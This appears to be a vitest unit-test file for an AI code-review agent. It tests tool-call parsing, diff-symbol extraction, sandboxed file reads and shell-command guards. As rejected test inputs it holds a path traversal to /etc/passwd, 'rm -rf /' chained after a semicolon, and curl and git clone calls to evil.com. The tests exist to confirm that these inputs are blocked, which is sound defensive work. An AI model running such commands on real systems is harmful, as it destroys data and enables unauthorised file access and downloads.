import { describe, it, expect, beforeAll, afterAll } from "vitest";
import { parseToolCall, parseToolCalls, serializeMcpContext, readFileLines, extractSymbolsFromDiffHeaders, executeAgentTool, tokenizeCommand } from "./reviewer.js";
import * as fs from "fs";
import * as path from "path";

describe("Reviewer Unit Tests", () => {

  describe("parseToolCall", () => {
    it("should parse standard tool call with double-quoted attributes", () => {
      const response = `<call:read_file file="src/cli.ts" start_line="10" end_line="20" />`;
      const result = parseToolCall(response);
      expect(result).not.toBeNull();
      expect(result?.name).toBe("read_file");
      expect(result?.args).toEqual({
        file: "src/cli.ts",
        start_line: 10,
        end_line: 20
      });
    });

    it("should parse tool call without call: prefix for allowed tools", () => {
      const response = `<read_file file="src/cli.ts" start_line="10" end_line="20" />`;
      const result = parseToolCall(response);
      expect(result).not.toBeNull();
      expect(result?.name).toBe("read_file");
      expect(result?.args).toEqual({
        file: "src/cli.ts",
        start_line: 10,
        end_line: 20
      });
    });

    it("should parse standard tool call with single-quoted attributes", () => {
      const response = `<call:trace_path symbol='McpClientHelper' recursive='true' />`;
      const result = parseToolCall(response);
      expect(result).not.toBeNull();
      expect(result?.name).toBe("trace_path");
      expect(result?.args).toEqual({
        symbol: "McpClientHelper",
        recursive: true
      });
    });

    it("should handle boolean type coercion correctly", () => {
      const response = `<call:search_code query="test" case_sensitive="false" />`;
      const result = parseToolCall(response);
      expect(result?.args.case_sensitive).toBe(false);
    });

    it("should fallback to raw string representation for unsafe integers to prevent precision loss", () => {
      const response = `<call:read_file file="large.log" start_line="9007199254740992" />`; // MAX_SAFE_INTEGER + 1
      const result = parseToolCall(response);
      expect(result?.args.start_line).toBe("9007199254740992");
    });

    it("should parse run_terminal_command tool call tags correctly", () => {
      const response = `<call:run_terminal_command command="echo hello" />`;
      const result = parseToolCall(response);
      expect(result).not.toBeNull();
      expect(result?.name).toBe("run_terminal_command");
      expect(result?.args.command).toBe("echo hello");
    });

    it("should parse tool calls with '>' inside attributes (e.g. command redirects)", () => {
      const response = `<call:run_terminal_command command="grep 'foo' . 2>/dev/null | head -10" />`;
      const result = parseToolCall(response);
      expect(result).not.toBeNull();
      expect(result?.name).toBe("run_terminal_command");
      expect(result?.args.command).toBe("grep 'foo' . 2>/dev/null | head -10");
    });

    it("should return null for malformed XML or text without call tags", () => {
      const response = "This is a normal assistant message without any tool calls.";
      expect(parseToolCall(response)).toBeNull();
    });

    it("should parse multiple tool calls in parallel using parseToolCalls", () => {
      const response = `
        <call:search_code query="extractSymbolNames" />
        <call:search_code query="runStaticAnalysis" />
        <call:read_file file="src/cli.ts" start_line="5" end_line="10" />
      `;
      const calls = parseToolCalls(response);
      expect(calls.length).toBe(3);
      expect(calls[0].name).toBe("search_code");
      expect(calls[0].args.query).toBe("extractSymbolNames");
      expect(calls[1].name).toBe("search_code");
      expect(calls[1].args.query).toBe("runStaticAnalysis");
      expect(calls[2].name).toBe("read_file");
      expect(calls[2].args.file).toBe("src/cli.ts");
    });

    it("should ignore tool call tags inside code blocks or inline code", () => {
      const response = `
        This is an example tool call in a code block:
        \`\`\`typescript
        const call = '<call:trace_path symbol="SYMBOL_NAME" />';
        \`\`\`
        This is an inline example: \`<call:read_file file="test.ts" />\`.
        However, this is a real call outside any blocks:
        <call:search_code query="actualQuery" />
      `;
      const calls = parseToolCalls(response);
      expect(calls.length).toBe(1);
      expect(calls[0].name).toBe("search_code");
      expect(calls[0].args.query).toBe("actualQuery");
    });
  });

  describe("extractSymbolsFromDiffHeaders", () => {
    it("should extract identifiers from TypeScript hunk headers", () => {
      const diff = `@@ -10,3 +10,4 @@ function myFunction(a, b) {`;
      const symbols = extractSymbolsFromDiffHeaders(diff);
      expect(symbols).toContain("myFunction");
      expect(symbols).not.toContain("function");
    });

    it("should extract identifiers from Go hunk headers including receivers", () => {
      const diff = `@@ -50,6 +50,7 @@ func (r *Repo) IndexWorkspace() error {`;
      const symbols = extractSymbolsFromDiffHeaders(diff);
      expect(symbols).toContain("IndexWorkspace");
      expect(symbols).not.toContain("Repo");
      expect(symbols).not.toContain("func");
    });

    it("should extract identifiers from Java hunk headers", () => {
      const diff = `@@ -15,4 +15,5 @@ public void myJavaMethod(String input) {`;
      const symbols = extractSymbolsFromDiffHeaders(diff);
      expect(symbols).toContain("myJavaMethod");
      expect(symbols).not.toContain("String");
      expect(symbols).not.toContain("input");
      expect(symbols).not.toContain("public");
      expect(symbols).not.toContain("void");
    });
  });

  describe("readFileLines", () => {
    const testFilename = `temp_test_file_${Math.random().toString(36).substring(7)}.txt`;
    const tempFile = path.resolve(process.cwd(), testFilename);

    beforeAll(() => {
      fs.writeFileSync(tempFile, "line1\nline2\nline3\nline4\nline5", "utf-8");
    });

    afterAll(() => {
      if (fs.existsSync(tempFile)) {
        fs.unlinkSync(tempFile);
      }
    });

    it("should read specified range of lines successfully from valid file", () => {
      const result = readFileLines(testFilename, 2, 4);
      expect(result).toBe("line2\nline3\nline4");
    });

    it("should block path traversal outside project directory", () => {
      const result = readFileLines("../../../etc/passwd", 1, 10);
      expect(result).toBe("Security Error: Cannot read files outside the project directory.");
    });

    it("should block absolute paths outside project directory", () => {
      const result = readFileLines("/etc/passwd", 1, 10);
      expect(result).toBe("Security Error: Cannot read files outside the project directory.");
    });

    it("should return error message for non-existent files", () => {
      const result = readFileLines("non_existent_file.xyz", 1, 5);
      expect(result).toContain("Error: File 'non_existent_file.xyz' does not exist.");
    });
  });

  describe("executeAgentTool read_file", () => {
    const mockMcp = {} as any;

    it("should reject non-digit strings for line numbers", async () => {
      const toolCall = {
        name: "read_file",
        args: { file: "src/cli.ts", start: "true", end: "10" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Error: Invalid line range");
    });
  });

  describe("executeAgentTool run_terminal_command", () => {
    // Mock McpClientHelper as we don't need a real MCP connection for run_terminal_command
    const mockMcp = {} as any;

    it("should run a simple command successfully", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "echo hello" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Command executed successfully.");
      expect(result).toContain("hello");
    });

    it("should return failure details when command fails", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "non_existent_command_xyz_123" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Command failed.");
    });

    it("should reject commands containing forbidden shell metacharacters", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "echo hello; rm -rf /" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject commands trying to invoke blocked binaries", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "curl http://evil.com" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject commands containing brace expansion", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "echo {1..5}" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject commands executing node with eval flags", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "node -e 'console.log(1)'" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject commands executing blocked git/scp/rsync", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "git clone http://evil.com" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject commands trying to run python completely", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "python malicious.py" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should reject full path blocked binaries like /usr/bin/curl", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "/usr/bin/curl http://example.com" }
      };
      const result = await executeAgentTool(mockMcp, toolCall, 5000);
      expect(result).toContain("Security Error");
    });

    it("should abort and return failure on timeout", async () => {
      const toolCall = {
        name: "run_terminal_command",
        args: { command: "sleep 2" }
      };
      // Run with 50ms timeout — spawnSync returns error with ETIMEDOUT
      const result = await executeAgentTool(mockMcp, toolCall, 50);
      expect(result).toContain("Command failed.");
    });
  });

  describe("tokenizeCommand", () => {
    it("should split simple space-separated commands", () => {
      expect(tokenizeCommand("npm test")).toEqual(["npm", "test"]);
      expect(tokenizeCommand("tsc --noEmit")).toEqual(["tsc", "--noEmit"]);
    });

    it("should handle double-quoted arguments", () => {
      expect(tokenizeCommand('echo "hello world"')).toEqual(["echo", "hello world"]);
    });

    it("should handle single-quoted arguments", () => {
      expect(tokenizeCommand("echo 'hello world'")).toEqual(["echo", "hello world"]);
    });

    it("should handle mixed quoted and unquoted args", () => {
      expect(tokenizeCommand('tsc --project "tsconfig.json" --noEmit')).toEqual([
        "tsc", "--project", "tsconfig.json", "--noEmit"
      ]);
    });

    it("should return empty array for empty string", () => {
      expect(tokenizeCommand("")).toEqual([]);
      expect(tokenizeCommand("   ")).toEqual([]);
    });

    it("should handle escaped quotes correctly without breaking tokens", () => {
      expect(tokenizeCommand('echo "hello \\"world\\""')).toEqual(["echo", 'hello "world"']);
    });
  });

  describe("serializeMcpContext & Pruning", () => {
    const mockSymbolData = [
      {
        filepath: "src/orchestrator/mcp-client.ts",
        symbol: "McpClientHelper",
        definition: "export class McpClientHelper {\n  projectName: string;\n  async callTool(name: string, args: any) {\n    return await this.client.callTool({ name, arguments: args });\n  }\n}",
        relations: [
          { name: "runReview calls McpClientHelper" }
        ]
      }
    ];

    it("should serialize full context (Level 0)", () => {
      const result = serializeMcpContext(mockSymbolData, { includeRelations: true, truncateDefinitions: false });
      expect(result).toContain("### File: src/orchestrator/mcp-client.ts");
      expect(result).toContain("#### Symbol: McpClientHelper");
      expect(result).toContain("McpClientHelper");
      expect(result).toContain("runReview calls McpClientHelper");
    });

    it("should prune relations (Level 1)", () => {
      const result = serializeMcpContext(mockSymbolData, { includeRelations: false, truncateDefinitions: false });
      expect(result).toContain("export class McpClientHelper");
      expect(result).not.toContain("runReview calls McpClientHelper");
    });

    it("should truncate definitions (Level 2)", () => {
      const longSymbolData = [
        {
          filepath: "src/foo.ts",
          symbol: "longFunc",
          definition: Array(30).fill("console.log('line');").join("\n"),
          relations: []
        }
      ];
      const result = serializeMcpContext(longSymbolData, { includeRelations: false, truncateDefinitions: true });
      expect(result).toContain("... [definition truncated for context budget] ...");
      // Should have 15 lines of code + truncation marker
      const lines = result.split("\n");
      const codeBlockLines = lines.filter(l => l.includes("console.log('line');"));
      expect(codeBlockLines.length).toBe(15);
    });
  });

});
